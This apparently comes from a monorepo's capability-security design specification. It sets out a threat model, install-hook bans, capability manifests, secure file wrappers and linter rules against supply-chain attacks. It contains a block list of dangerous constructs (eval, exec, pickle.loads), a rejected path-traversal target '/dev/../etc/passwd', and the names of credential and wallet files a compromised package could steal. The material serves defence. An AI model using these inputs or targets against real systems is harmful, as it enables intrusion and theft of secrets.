# 13 — Capability Security

## Overview

This specification defines a capability-based security system for the coding-adventures
monorepo. It addresses one question: **if a maintainer's credentials are compromised, what
prevents an attacker from publishing malicious code?**

The system is not a runtime sandbox. It is **friction engineering** — a series of layered
barriers where each layer is bypassable in isolation, but every bypass requires a separate
visible action that leaves an audit trail. The combination makes attacks slow, loud, and
reviewable. The only hard stop is a hardware security key (YubiKey/FIDO2) — everything
else is speed bumps that produce evidence.

## Threat Model

### Attacker Profile

The attacker has full access to a maintainer's GitHub account: password, session tokens,
personal access tokens. They can push commits, create branches, create releases, approve
pull requests, and potentially modify CI/CD workflows.

### Attacker Goal

Publish a new version of an existing package to a public registry (PyPI, RubyGems, npm)
containing malicious code — typically data exfiltration, cryptocurrency wallet theft, or
credential harvesting. The malicious version reaches downstream users who run `pip install`
or `gem install`.

### Assumptions (What the Attacker Cannot Do)

1. **Physical hardware access.** The attacker cannot touch the maintainer's hardware
   security key. YubiKeys require a physical press to sign; FIDO2 keys cannot be cloned
   or operated remotely.

2. **Simultaneous multi-account compromise.** The attacker compromises one maintainer,
   not all of them at the same time.

### The Honesty Principle

This system is "purely on the developer front." A developer who does not initialize the
secure wrappers, does not use SecureFile, and turns off the linter can bypass everything
except the hardware-key gate. But every such bypass produces a diff visible in pull
requests, git history, and CI logs.

We document every bypass path and its visibility. Security through obscurity is not
security at all.

---

## The Friction Stack

The system has seven layers. Each is designed to slow an attacker and create audit trail.
The table below is honest about what it takes to bypass each layer.

```
┌─────────────────────────────────────────────────────────────────────┐
│  Layer 0: Zero External Dependencies                                │
│  ┌───────────────────────────────────────────────────────────────┐  │
│  │  Layer 0b: No Install Hooks                                   │  │
│  │  ┌─────────────────────────────────────────────────────────┐  │  │
│  │  │  Layer 1: Capability Manifest                            │  │  │
│  │  │  ┌───────────────────────────────────────────────────┐   │  │  │
│  │  │  │  Layer 2: Secure Wrappers                         │   │  │  │
│  │  │  │  ┌─────────────────────────────────────────────┐  │   │  │  │
│  │  │  │  │  Layer 3: Linter Rules + Banned Constructs  │  │   │  │  │
│  │  │  │  │  ┌──────────────────────────────────────┐   │  │   │  │  │
│  │  │  │  │  │  Layer 4: CI Gate (Static Analysis)  │   │  │   │  │  │
│  │  │  │  │  │  ┌───────────────────────────────┐   │   │  │   │  │  │
│  │  │  │  │  │  │  Layer 5: Hardware-Key Gate   │   │   │  │   │  │  │
│  │  │  │  │  │  │  ┌────────────────────────┐   │   │   │  │   │  │  │
│  │  │  │  │  │  │  │  Layer 6: Sandbox Fuzz │   │   │   │  │   │  │  │
│  │  │  │  │  │  │  └────────────────────────┘   │   │   │  │   │  │  │
│  │  │  │  │  │  └───────────────────────────────┘   │   │  │   │  │  │
│  │  │  │  │  └──────────────────────────────────────┘   │  │   │  │  │
│  │  │  │  └─────────────────────────────────────────────┘  │   │  │  │
│  │  │  └───────────────────────────────────────────────────┘   │  │  │
│  │  └─────────────────────────────────────────────────────────┘  │  │
│  └───────────────────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────────────────┘
```

| # | Layer | Threat Mitigated | How to Bypass | Trail Left by Bypass |
|---|-------|-----------------|---------------|---------------------|
| 0 | **Zero Dependencies** | Dependency confusion, transitive hijacking, event-stream-style attacks | N/A — no dependencies exist | N/A — attack surface removed entirely |
| 0b | **No Install Hooks** | Malicious post-install scripts (most common PyPI/npm malware vector) | N/A — hooks banned by policy, verified by CI | N/A — attack surface removed entirely |
| 1 | **Capability Manifest** | Malicious code uses undeclared OS capabilities | Edit the JSON manifest | Diff visible in PR; requires signed approval |
| 2 | **Secure Wrappers** | Direct stdlib calls bypass capability checks at dev time | Don't use them | Linter catches it at Layer 3 |
| 3 | **Linter Rules** | Raw stdlib usage or dynamic code execution sneaks past review | Edit linter config | Config change visible in diff |
| 4 | **CI Gate (Static)** | Modified code or config passes local checks | Modify CI workflow files | CODEOWNERS blocks; diff visible in git |
| 5 | **Hardware-Key Gate** | All merges to main and all publishes | **Cannot bypass remotely** | N/A — hard stop |
| 6 | **Sandbox Fuzz** | Static analysis misses dynamic capability usage | Modify CI workflow | Kernel-level enforcement; CODEOWNERS blocks |

### Cost to Attacker

An attacker with stolen GitHub credentials but no physical YubiKey hits **two independent
hard stops**:

1. **Cannot merge to main.** All commits to main require hardware-key-signed commits via
   GitHub branch protection.
2. **Cannot publish.** All publishes require a hardware-key-signed approval file (Python,
   Ruby) or a hardware-key-signed tag (Go).

Everything before the hardware-key gate is friction that creates audit trail. An attacker
who tries to bypass the linter, edit the manifest, or modify CI workflows leaves a trail
of suspicious diffs that make the compromise visible.

---

## Layer 0: Zero External Dependencies

### The Problem

The majority of real-world supply chain attacks exploit the dependency resolution process:

- **Dependency confusion** (PyTorch/torchtriton, 2023): An attacker registers a public
  package with the same name as a private dependency. The package manager fetches the
  malicious public version because it has a higher version number.

- **Transitive dependency hijacking** (event-stream, 2018): An attacker takes over a
  deeply nested dependency that nobody reviews. The malicious code rides into thousands of
  applications through the dependency tree.

- **MITM during resolution**: Package managers fetch dependencies over the network. Any
  compromise along the network path can substitute malicious packages.

### The Solution

Every published package from this monorepo is **self-contained with zero external
dependencies**. This eliminates the entire class of dependency-based attacks.

```
What the user installs:          What runs:
┌────────────────────────┐       ┌────────────────────────┐
│ ca-cpu-simulator       │       │ ca-cpu-simulator       │
│                        │  ══>  │ ├── gates.py (vendored)│
│ install_requires: []   │       │ ├── arith.py (vendored)│
│ (zero dependencies)    │       │ └── clock.py (vendored)│
└────────────────────────┘       └────────────────────────┘
```

### How It Works

In development, packages import each other normally through local paths. At publish time,
the build tool **vendors** dependency source code directly into the published artifact:

1. The build tool reads the package's dependency list from `pyproject.toml`, `.gemspec`, or
   `go.mod`.
2. For each monorepo dependency, it copies the source files into a `_vendored/` directory
   inside the package.
3. It rewrites imports to point to the vendored copies.
4. It strips all dependency declarations from the published metadata — `install_requires`
   becomes `[]`, `add_dependency` calls are removed.
5. It generates a `vendor_manifest.json` recording exactly what was vendored.

### Vendor Manifest Format

```json
{
  "vendored_dependencies": [
    {
      "package": "python/logic-gates",
      "version": "0.1.0",
      "source_commit": "abc123def456",
      "vendored_at": "2026-03-19T10:00:00Z",
      "files": ["gates.py", "utils.py"]
    }
  ]
}
```

The `source_commit` field is critical: it pins the vendored code to an exact commit. CI
verifies that the vendored files match the declared commit SHA. An attacker cannot tamper
with vendored code without the hash check catching it.

### Automated Re-Vendoring

When a dependency package (e.g., `logic-gates`) receives a bug fix:

1. A CI job identifies all packages that vendor `logic-gates`.
2. It creates a pull request with the updated vendored source for each affected package.
3. The PR includes a diff of what changed in the vendored code.
4. **A maintainer must approve each re-publish with a hardware-key signature.** No package
   reaches any registry without explicit human approval and a physical YubiKey touch.
5. Once approved, the publish workflow runs for each affected package.

The automation handles the chore. The human handles the authorization.

### Trade-Offs

We are honest about the costs:

- **Larger package sizes.** Vendored code is duplicated across packages. A user who
  installs both `ca-cpu-simulator` and `ca-arithmetic` gets two copies of `logic-gates`.
  This is acceptable for educational packages measured in kilobytes, not megabytes.

- **Bug fix propagation requires re-publishing.** Fixing a bug in `logic-gates` requires
  re-publishing every package that vendors it. The automated re-vendoring workflow handles
  the mechanical work, but each re-publish requires hardware-key approval.

- **Version drift.** The vendored copy is frozen at a specific commit. Downstream packages
  may contain older versions of vendored code until explicitly re-vendored.

---

## Layer 0b: No Install Hooks

### The Problem

The most common delivery mechanism for malicious packages is the **install-time hook**.
When a user runs `pip install malicious-package`, the package's `setup.py` can execute
arbitrary code — download malware, steal credentials, install backdoors — before the user
ever imports the package.

Every major registry has seen this attack:

- PyPI: Malicious `setup.py` with custom `install` commands
- npm: `preinstall` and `postinstall` scripts in `package.json`
- RubyGems: `extensions` and `extconf.rb` executing native compilation steps

### The Solution

All published packages from this monorepo contain **zero install-time executable code**.
This is enforced by policy, verified by CI, and validated in the publish pipeline.

### What Is Banned

| Language | Banned Artifacts | What They Do |
|----------|-----------------|-------------|
| **Python** | `setup.py` with custom commands | Executes arbitrary Python during `pip install` |
| **Python** | `[build-system]` post-install hooks | Runs code after package installation |
| **Python** | `data_files` pointing to executables | Places executables on the user's system |
| **Ruby** | `extensions` in gemspec | Triggers native compilation during `gem install` |
| **Ruby** | `extconf.rb` | Runs arbitrary Ruby during native extension build |
| **Ruby** | `post_install_message` with instructions to run commands | Social engineering |
| **Go** | `init()` functions performing IO | Executes side effects on package import |
| **TypeScript** | `preinstall`/`postinstall` in `package.json` | Executes arbitrary shell commands during `npm install` |

### Enforcement

The publish pipeline scans the built artifact (wheel, gem, tarball) before uploading:

1. Python wheels are inspected for `setup.py`, `setup.cfg` with custom commands, and
   `entry_points` that are not explicitly declared.
2. Ruby gems are inspected for `extensions` and `extconf.rb`.
3. TypeScript tarballs are inspected for `preinstall`, `postinstall`, `prepare` scripts.
4. Go packages are scanned for `init()` functions that call OS-level functions.

If any install-time executable code is found, the publish fails.

---

## Layer 1: Capability Manifest

### The Core Idea

Every package has an effective OS-capability profile. New scaffolded packages
and packages whose metadata is repaired declare that profile explicitly in
`required_capabilities.json`. Legacy packages may omit the file; absence is the
equivalent zero-capability profile. Most packages in this monorepo require
**zero capabilities** — they are pure computation that takes values in and
returns values out, with no interaction with the filesystem, network,
processes, or environment.

This is inspired by OpenBSD's `unveil()` system call, which allows a process to declare
exactly which filesystem paths it will access. After the declaration, all other paths
become invisible. We apply the same principle at the package level: a package declares
what it needs, and everything else is denied.

### Capability Taxonomy

Capabilities use the format `category:action:target`, modeled after `unveil()`'s
path-level granularity.

```
category:action:target
   │       │      │
   │       │      └── What specific resource (path, host:port, variable name)
   │       └── What operation (read, write, connect, exec)
   └── What kind of resource (fs, net, proc, env, audio, ...)
```

| Category | Actions | Target Format | Examples |
|----------|---------|---------------|---------|
| `fs` | `read`, `write`, `create`, `delete`, `list` | Relative or absolute path, supports globs | `fs:read:../../grammars/*.tokens` |
| `net` | `connect`, `listen`, `dns` | `host:port` or `*:port` | `net:connect:api.example.com:443` |
| `proc` | `exec`, `fork`, `signal` | Command name or `*` | `proc:exec:git` |
| `env` | `read`, `write` | Variable name or `*` | `env:read:HOME` |
| `ffi` | `call`, `load` | Library name or `*` | `ffi:load:libssl` |
| `time` | `read`, `sleep` | `*` | `time:read:*` |
| `stdin` | `read` | `*` | `stdin:read:*` |
| `stdout` | `write` | `*` | `stdout:write:*` |
| `rand` | `read` | `*` | `rand:read:*` |
| `thread` | `spawn`, `message` | Worker, thread or actor role, or `*` | `thread:spawn:decode-pool` |
| `ui` | `read`, `write`, `event` | View or DOM subtree, or `*` | `ui:event:#editor` |
| `audio` | `write` | `default`, a device label, or `*` | `audio:write:default` |
| `clipboard` | `read`, `write` | `default` | `clipboard:write:default` |
| `gpu` | `exec` | `default`, an adapter label, or `*` | `gpu:exec:default` |
| `serial` | `read`, `write` | A label, `COM<n>`, or a `/dev/` path or restricted glob (see Serial targets) | `serial:read:/dev/ttyUSB*` |
| `bluetooth` | `list`, `connect` | `service:<uuid>`, a peripheral label, or `*` | `bluetooth:connect:service:0000180d-0000-1000-8000-00805f9b34fb` |
| `hid` | `list`, `connect` | `vid:pid`, `usage:<page>:<id>`, or `*` | `hid:connect:1050:0407` |
| `notification` | `write` | `default` | `notification:write:default` |

In the string form the target is everything after the second colon, so a
target may itself contain colons.

`stdout` is the taxonomy's unified process-output category: it covers writes
to both standard output and standard error. Both streams therefore use
`stdout:write:*`.

`rand`, `thread` and `ui` exist so that a unit test can run against a
simulated host that controls every source of nondeterminism (VER00 §6.3):

- `rand:read:*` is a draw from ambient entropy: the OS random source, or a
  generator that seeds itself from it. A generator seeded with a value the
  caller supplies is pure computation and needs no capability.
- `thread:spawn:{role}` starts a concurrent unit of execution inside the
  process (an OS thread, a goroutine, a Web Worker, an OCaml domain, an
  actor). `thread:message:{role}` sends to or receives from one across a
  thread boundary. A new *process* is still `proc:fork` or `proc:exec`.
- `ui:read:{view}` reads a view's state, `ui:write:{view}` changes it
  (including dispatching a synthetic event), and `ui:event:{view}` receives
  user input from it. A view is a DOM subtree root or a native view
  identifier.

D21 ("Nondeterminism categories") gives the full semantics and which
enforcement layers cover each pair today.

#### Device categories

The last seven rows of the table name host devices and device-like services.
They use only action names the taxonomy already had, so the action vocabulary
does not grow.

| Pair(s) | Meaning | Narrow interface |
|---------|---------|------------------|
| `audio:write` | Send sound to an audio output | `AudioOutput.play(buffer)`; no enumeration |
| `clipboard:read`, `clipboard:write` | Read or replace the system clipboard's text | Separate `ClipboardReader.readText` and `ClipboardWriter.writeText` |
| `gpu:exec` | Run work on a graphics adapter | `GpuDevice.acquire()` returns an opaque provider handle |
| `serial:read`, `serial:write` | Receive from or control a serial port | `SerialReader` / `SerialWriter`, each bound to one port |
| `bluetooth:list`, `bluetooth:connect` | Discover peripherals, or open a connection to one | `BluetoothScanner.scan`; `BluetoothConnector.connect` returns a byte channel |
| `hid:list`, `hid:connect` | Discover human interface devices, or open one | `HidEnumerator.list`; `HidConnector.open` |
| `notification:write` | Show a system notification | `Notifier.notify(title, body)` |

Each interface is the *whole* authority that its pair hands over. An
`AudioOutput` cannot list devices, and a `ClipboardWriter` cannot read what the
user last copied. This is the difference between lending someone a letter slot
and lending them the front-door key.

**Target grammar.** The grammar is closed. A target that does not fit its
category's row is an error, not a narrower or wider grant.

| Category | A valid target is exactly one of |
|----------|----------------------------------|
| `audio`, `gpu` | `default`, a label, or `*` |
| `clipboard`, `notification` | `default` |
| `bluetooth` | `service:<uuid>`, a label, or `*` |
| `hid` | `<vid>:<pid>`, `usage:<page>:<id>`, or `*` |
| `serial` | a label, `COM<n>`, or a `/dev/` path or glob (below) |

- A **label** matches `[A-Za-z0-9][A-Za-z0-9._-]*`. It is case-sensitive, is
  chosen by the application and is never `default`. It therefore holds no `/`,
  `\`, `:` or `*`. The application binding maps each label to a real device.
  The library never performs that mapping, so a library cannot redirect its own
  grant.
- `default` is the device the host picks when the user has not chosen one. It is
  a reserved word, not a label.
- `service:<uuid>` uses the full 128-bit UUID in lowercase hyphenated form.
- `<vid>:<pid>` is a USB-style vendor and product ID, and `usage:<page>:<id>` is
  a HID usage page and usage ID. Every number is four lowercase hex digits
  (`1050:0407`, `usage:f1d0:0001`), so that exact matching is well defined.

Every validator MUST reject the whole manifest if a device target does not match
its category's grammar. Device targets MUST NOT be passed to the path or
host:port matcher; they compare as whole strings, except the lone `*` and serial
globs. `*` is not valid for clipboard or notification.

The matcher rule is not a formality. The existing path matchers read a target
that contains `:` and no `/` as `host:port`, so `1050:*` handed to one would
match every product from that vendor, and `service:*` every Bluetooth service.

The language-neutral fixture
`code/specs/fixtures/capability-security-v1/targets.json` is the executable form
of these grammars and of the matching rules below. Every validator tests the
valid and invalid rows, and every matcher tests the match rows.

**Serial targets.** A serial target is a label (no `/`, `\`, `:` or `*`, and
not `COM<n>`), `COM<n>` with no glob, or an absolute path under `/dev/`. A glob
may appear only as `*` inside the final segment, after a literal prefix of
`tty` or `cu.` plus at least one character. `**`, `.` or `..` segments and `\\.\` forms
are rejected. So that the grammar stays closed, every path segment matches
`[A-Za-z0-9._-]+`, with `*` as the only extra character and only in a glob, and
empty segments and trailing slashes are rejected. The backend MUST resolve symlinks, match the RESOLVED path, and
refuse anything that is not a serial character device. A path or glob never
covers a label, and a label never covers a path. In a glob, `*` matches zero or
more characters other than `/`; the requested path is always literal. `COM<n>`
means `COM[1-9][0-9]*`.

| Serial target | Verdict |
|---------------|---------|
| `gps-receiver`, `COM3`, `/dev/ttyACM0` | valid |
| `/dev/ttyUSB*`, `/dev/cu.usbmodem*` | valid |
| `*`, `COM*`, `/dev/*`, `/dev/tty*`, `/dev/**` | rejected |
| `/dev/../etc/passwd`, `\\.\COM3` | rejected |

Stable by-id names (`/dev/serial/by-id/...`) are symlinks, so a path grant on
one would never match the resolved path. Express them as labels that the
application binding maps to the by-id name. They are not path grants.

**Matching and attenuation.** These rules apply the "grant the smallest
authority" principle to devices:

1. Targets match exactly. The only patterns are the lone `*` (for `audio`,
   `gpu`, `bluetooth` and `hid`) and serial globs.
2. `default` does not cover a named device, and a named grant does not cover
   `default`, even when both happen to reach the same hardware today.
3. No action implies another. `clipboard:write` cannot read, `hid:connect`
   cannot list, and `serial:read` cannot write. Setting a serial port's line
   control or baud rate changes what the port does, so it needs
   `serial:write`.
4. A `*` target, or a serial glob, needs explicit review.
5. Delegation may only narrow. Delegation hands over a new attenuated handle,
   never the original. If it cannot be shown that the requested target or glob
   is a subset of the held one, refuse. A holder of `audio:write:*` may hand a
   dependency `audio:write:default`; nothing turns the latter back into the
   former.

| Held grant | Requested | Result |
|------------|-----------|--------|
| `audio:write:default` | play on `default` | allowed |
| `audio:write:default` | play on `studio-monitors` | denied |
| `audio:write:studio-monitors` | play on `default` | denied |
| `audio:write:*` | play on either | allowed |
| `serial:read:/dev/ttyUSB*` | read `/dev/ttyUSB1` | allowed |
| `serial:read:/dev/ttyUSB*` | set the baud rate of `/dev/ttyUSB1` | denied |

**HID and Bluetooth scope.** One physical device can offer several things, and a
grant for one of them must not quietly hand over the rest.

- A `usage:` grant on a composite device opens only the matching collection.
- A `<vid>:<pid>` grant opens all of the device's interfaces, so it needs the
  same explicit review as `*`.
- A grant for `service:<uuid>` covers discovering, or connecting to, that one
  service. A Bluetooth service channel never exposes other GATT services.
- Keyboard and keypad usages require explicit review, because reading them is
  reading what the user types.

**Who declares what.**

- A library that accepts an injected capability still declares it. The
  manifest says what the code *does* with a device, whoever constructed the
  handle.
- Generated interfaces never default to a native backend. The application
  passes one in, explicitly.
- A native backend declares both the semantic pair and its `ffi` pair, for
  example `audio:write:default` and `ffi:call:AudioToolbox`. The `ffi` pair says
  *how* the code reaches the host; the new pair says *what* it does there.
- A backend that reaches a device through a helper program declares both the
  semantic pair and `proc:exec:<program>`, for example
  `clipboard:write:default` plus `proc:exec:pbcopy`. Holding `proc:exec` does
  not satisfy the semantic pair.

**Why there is no `device` category and no `audio:read`.** A generic `device`
category would be an "everything" category: one grant would cover a speaker, a
serial line and a security key. D21 forbids that shape. `audio:read` is absent
because nothing in this repository captures from a microphone, and no camera
pair exists because nothing captures from a camera. A new device class, or a
new action on one of these categories, needs an amendment to this
specification first.

#### Browser persistence

`localStorage` and IndexedDB are files by another name: they outlive the page
and hold bytes under a key. They are not a new category. Declare them as
`fs:read` and `fs:write` with a `web-storage:<name>` target, where `<name>` is
the application's name for one store, for example
`fs:write:web-storage:lesson-progress`. Removing an entry or clearing a store
changes that store and is declared as `fs:write`.

The form is as closed as the device grammars. `<name>` matches
`[A-Za-z0-9._-]+`, with no globs. `web-storage:` targets match only by exact
string. No other fs target, including `*` and `**`, covers one. Only `read` and
`write` are valid with this form. Every validator MUST reject the whole
manifest if an `fs` target starting with `web-storage:` does not match this
form, including a glob or an action other than `read` or `write`. Path
providers MUST refuse it. An analyzer MUST NOT treat a `web-storage:`
declaration as covering a detected filesystem read or write. An OS sandbox
planner MUST report a `web-storage:` rule as unsupported, since no kernel rule
or host broker reaches browser storage.

#### Closed category/action contract

Category and action are a pair, not two independent vocabularies. A manifest
MUST use one of the 36 pairs in the table above. An action that is valid for a
different category is still invalid; for example, `fs:connect`, `net:read`,
`stdout:read`, `proc:spawn`, `ui:message`, `audio:read` and `hid:read` MUST be
rejected.

The counts follow from the table. There are 18 categories and a union of 17
actions, so 18 x 17 = 306 combinations can be written; 36 are valid (25 original
pairs plus 11 device pairs) and the other 306 - 36 = 270 are invalid.

The language-neutral fixture
`code/specs/fixtures/capability-security-v1/taxonomy.json` is the executable
form of this table. It lists the categories, the action union, the allowed
pairs, and the expected number of invalid cross-pairs. Its schema is
`code/specs/schemas/capability_taxonomy.schema.json`.

**Rollout status.** Slice S2 moved the fixture, the schemas, the validators and
the matchers to 36 pairs, 270 invalid cross-pairs and the target grammars above.
The analyzer escape tables for the device categories arrive in S3, and no
package declares a device pair until S4 (see
[Device category rollout](#device-category-rollout)).

The manifest `version` stays `1`: the change only adds values. A
schema-conforming validator that predates it rejects the new pairs; it never
misreads them.

The TypeScript and Python analyzer loaders also accept their own closed list of
legacy string shorthands (for example `net:socket` or `process:exec`), and
`category:action[:target]` strings built from the table above (a device string
MUST carry a target). Any other string, and any object entry whose pair is not
in the table, rejects the whole manifest.

The D18 Chief of Staff `SKILL.md` parser accepts a subset of the pairs and
rejects the rest, including every device pair. That is fail-closed, not
complete: its permission mapping would silently drop a device pair, so it must
not accept one until it can grant it.

Every manifest schema and every ingestion or enforcement boundary MUST:

1. recognize all 36 declared category/action pairs, with both manifest schemas
   accepting all 36;
2. reject all 270 other combinations drawn from the known category and action
   vocabularies;
3. reject unknown categories and unknown actions;
4. reject the whole manifest before generation, analysis, or cage construction
   rather than dropping, weakening, or converting an invalid declaration; and
5. test its local pair table exhaustively against the shared fixture.

An enforcement backend that cannot safely implement one of the 36 recognized
pairs MUST return an explicit unsupported-capability error before replacing or
emitting output, and an OS sandbox planner MUST refuse to launch a plan that
holds a pair it cannot enforce. It MUST NOT emit an empty namespace, a TODO, or an unguarded
operation. This permits capability-aware runtimes and analyzers to accept the
whole taxonomy while allowing narrower code generators to fail closed.

The shared fixture is a conformance oracle, not a runtime dependency. Published
packages embed the closed pair table so validation remains available without a
repository checkout.

### Why This Granularity Matters

Consider the difference between these two declarations:

```
COARSE:  "This package needs filesystem access"
FINE:    "This package needs to read ../../grammars/*.tokens"
```

The coarse declaration allows a compromised package to read `~/.ssh/id_rsa`,
`~/.bitcoin/wallet.dat`, `~/.aws/credentials`, or any other file on disk. The fine
declaration restricts it to exactly the grammar files it needs. Everything else is denied.

This is the **Principle of Least Privilege** (Saltzer and Schroeder, 1975): every program
should operate using the least set of privileges necessary to complete the job.

### Manifest Format

The manifest file `required_capabilities.json` lives at the root of the package directory,
alongside `BUILD` and `pyproject.toml`/`.gemspec`/`go.mod`.

**Default deny: no manifest = zero capabilities.** A legacy package without a
`required_capabilities.json` file is treated as pure computation with zero OS access. The
absence of the file IS the effective declaration: "this package needs nothing."

Scaffold generators emit explicit schema-v1 profiles so new packages can be
validated before they enter the repository. Backfilling an explicit empty
profile onto a legacy pure package is metadata hardening, not a capability
escalation. Adding a nonempty capability, or changing an existing nonempty
profile, is security-relevant and requires the Layer 5 approval:
- The presence of a new nonempty `required_capabilities.json` in a PR is a
  security-relevant signal.
- Reviewers and CI flag any new or changed capability object.
- Empty explicit profiles and absent legacy profiles both enforce zero OS
  access.

**A package that reads grammar files (the uncommon case):**

```json
{
  "$schema": "https://raw.githubusercontent.com/adhithyan15/coding-adventures/main/code/specs/schemas/required_capabilities.schema.json",
  "version": 1,
  "package": "python/lexer",
  "capabilities": [
    {
      "category": "fs",
      "action": "read",
      "target": "../../grammars/*.tokens",
      "justification": "Reads token definition files to build the lexer's DFA at initialization time."
    }
  ],
  "justification": "Lexer reads grammar definition files. No write, network, or process access needed."
}
```

### Schema Rules

- `version`: Integer. Currently `1`. Allows schema evolution.
- `package`: Must match the build tool's qualified name (e.g., `python/logic-gates`).
- `capabilities`: Array of capability objects. Empty array means pure computation.
- Each capability has `category`, `action`, `target`, and `justification`.
- Top-level `justification` explains the overall capability profile.
- `banned_construct_exceptions`: Optional array listing any banned dynamic constructs this
  package is exempted from using (see Layer 3). Requires hardware-key-signed approval.

### Current Package Audit

Based on a scan of all packages in the monorepo:

**Zero capabilities (~90% of packages):**
logic-gates, arithmetic, clock, fp-arithmetic, pipeline, cpu-simulator, arm-simulator,
riscv-simulator, wasm-simulator, intel4004-simulator, jvm-simulator, clr-simulator,
bytecode-compiler, virtual-machine, jit-compiler, assembler, cache, branch-predictor,
hazard-detection, directed-graph, html-renderer, grammar-tools

These packages are pure computation. They take values in and return values out. They do
not read files, open sockets, spawn processes, or access environment variables.

**`fs:read` for grammar files (~10% of packages):**
lexer, parser, python-lexer, python-parser, ruby-lexer, ruby-parser, javascript-lexer,
javascript-parser, typescript-lexer, typescript-parser

These packages read `.tokens` and `.grammar` files from the `code/grammars/` directory.
Each declares exactly which file patterns it reads.

**No packages currently need:** network, process, environment, FFI, or write access.

This audit dates from the first version of this specification and is not a
current inventory. In particular, packages that reach host devices are listed
under [Device category rollout](#device-category-rollout).

---

## Layer 2: Secure Wrappers

### The Core Idea

For each OS capability category, we provide a drop-in replacement module that checks the
capability manifest before delegating to the real stdlib function. These wrappers are
**developer-facing guardrails**, not security boundaries. The real enforcement happens at
the CI gate (Layer 4) and the sandbox (Layer 6).

### Why Wrappers If They're Not Security Boundaries?

Three reasons:

1. **Fail-fast during development.** A developer adding filesystem access to a package
   immediately gets a `CapabilityViolationError` instead of discovering the problem when
   CI runs 10 minutes later.

2. **Audit trail via `grep`.** Every place a package touches the OS goes through a wrapper.
   `grep -r "SecureFile" src/` shows every filesystem access point. This makes code review
   faster and more reliable.

3. **Linter hook point.** The linter (Layer 3) can flag raw stdlib calls and suggest the
   wrapper. The wrapper makes the capability system visible in the source code.

### Python Wrappers (`ca-secure-io`)

```python
# secure_io/fs.py

import json
from pathlib import Path


class CapabilityViolationError(Exception):
    """Raised when code attempts an operation not declared in
    required_capabilities.json.

    This error means the package tried to access a resource it did not
    declare. To fix it, add the appropriate capability to
    required_capabilities.json and get hardware-key approval.
    """
    pass


class SecureFile:
    """Drop-in replacement for file operations that checks the capability
    manifest before each operation.

    Usage:
        fs = SecureFile()          # loads required_capabilities.json
        data = fs.read("data.txt") # checks fs:read:data.txt permission
    """

    def __init__(self, manifest_path="required_capabilities.json"):
        self._allowed = self._load_manifest(manifest_path)

    def _load_manifest(self, path):
        manifest_file = Path(path)
        if not manifest_file.exists():
            return []
        with open(manifest_file) as f:       # noqa: CAP001
            manifest = json.load(f)
        return manifest.get("capabilities", [])

    def _check(self, category, action, target):
        for cap in self._allowed:
            if (cap["category"] == category
                    and cap["action"] == action
                    and self._target_matches(cap["target"], target)):
                return
        raise CapabilityViolationError(
            f"Denied: {category}:{action}:{target}\n"
            f"This package has not declared this capability.\n"
            f"Add it to required_capabilities.json and get hardware-key approval."
        )

    def _target_matches(self, pattern, actual):
        # ... glob matching logic ...
        pass

    def read(self, path):
        self._check("fs", "read", str(path))
        with open(path) as f:                # noqa: CAP001
            return f.read()

    def write(self, path, content):
        self._check("fs", "write", str(path))
        with open(path, "w") as f:           # noqa: CAP001
            f.write(content)
```

Note the `# noqa: CAP001` comments on the raw `open()` calls. The wrapper itself is the
one place where raw stdlib calls are allowed. The linter exempts these specific lines.

### Ruby Wrappers (`ca_secure_io`)

```ruby
# lib/ca/secure_io/secure_file.rb

module CA
  module SecureIO
    class CapabilityViolationError < StandardError; end

    class SecureFile
      def initialize(manifest_path: "required_capabilities.json")
        @allowed = load_manifest(manifest_path)
      end

      def read(path, **opts)
        check!("fs", "read", path.to_s)
        ::File.read(path, **opts)  # rubocop:disable CA/DirectFileAccess
      end

      def write(path, content, **opts)
        check!("fs", "write", path.to_s)
        ::File.write(path, content, **opts)  # rubocop:disable CA/DirectFileAccess
      end

      private

      def check!(category, action, target)
        return if @allowed.any? { |cap|
          cap["category"] == category &&
          cap["action"] == action &&
          target_matches?(cap["target"], target)
        }

        raise CapabilityViolationError,
          "Denied: #{category}:#{action}:#{target}\n" \
          "Add this capability to required_capabilities.json."
      end
    end
  end
end
```

### Go Wrappers (`ca-secure-io`)

```go
// secureio/fs.go
package secureio

import (
    "fmt"
    "os"
)

type CapabilityViolationError struct {
    Category string
    Action   string
    Target   string
}

func (e *CapabilityViolationError) Error() string {
    return fmt.Sprintf("capability denied: %s:%s:%s", e.Category, e.Action, e.Target)
}

func ReadFile(m *Manifest, path string) ([]byte, error) {
    if err := m.Check("fs", "read", path); err != nil {
        return nil, err
    }
    return os.ReadFile(path) //nolint:cap
}
```

---

## Layer 3: Linter Rules and Banned Constructs

### Restricted Standard Library Usage

The linter flags any direct use of OS-level stdlib functions. Developers must use the
secure wrappers (Layer 2) instead.

**Python — flagged by capability linter (rule `CAP001`):**

```python
# BAD — linter error CAP001
f = open("data.txt")
data = pathlib.Path("data.txt").read_text()
os.listdir(".")

# GOOD — uses secure wrapper
fs = SecureFile()
data = fs.read("data.txt")
```

**Ruby — flagged by custom RuboCop cop (`CA/DirectFileAccess`):**

```ruby
# BAD — cop violation
data = File.read("data.txt")
Dir.glob("*.txt")

# GOOD — uses secure wrapper
fs = CA::SecureIO::SecureFile.new
data = fs.read("data.txt")
```

**Go — flagged by custom go vet analyzer:**

```go
// BAD — vet warning
data, _ := os.ReadFile("data.txt")

// GOOD — uses secure wrapper
data, _ := secureio.ReadFile(manifest, "data.txt")
```

### Banned Dynamic Execution Constructs

These constructs are **banned outright** — no capability declaration can authorize them.
The linter hard-fails on any usage. They exist because they are the primary mechanism for
evading static analysis. An attacker who cannot use `eval()` or `__import__()` must use
direct imports, which the static analyzer catches trivially.

**Python — banned constructs:**

| Construct | Why It's Dangerous |
|-----------|-------------------|
| `eval()` | Executes arbitrary Python code from a string |
| `exec()` | Executes arbitrary Python statements from a string |
| `compile()` | Creates code objects from strings (precursor to eval/exec) |
| `__import__()` | Imports modules by string name, evading static import analysis |
| `importlib.import_module()` | Same as `__import__()` but official API |
| `getattr()` on modules | Accesses module attributes by string, enabling dynamic capability access |
| `globals()` / `locals()` | Provides dict access to scope, enabling injection |
| `pickle.loads()` | Deserializes arbitrary Python objects, including code |
| `marshal.loads()` | Deserializes Python bytecode |
| `ctypes` | Calls arbitrary C functions, bypassing all Python-level restrictions |

**Ruby — banned constructs:**

| Construct | Why It's Dangerous |
|-----------|-------------------|
| `eval()` | Executes arbitrary Ruby code from a string |
| `instance_eval()` | Evaluates code in the context of an object |
| `class_eval()` / `module_eval()` | Evaluates code in the context of a class/module |
| `send()` with non-literal argument | Calls any method by string name |
| `public_send()` with non-literal argument | Same, respects visibility but still dynamic |
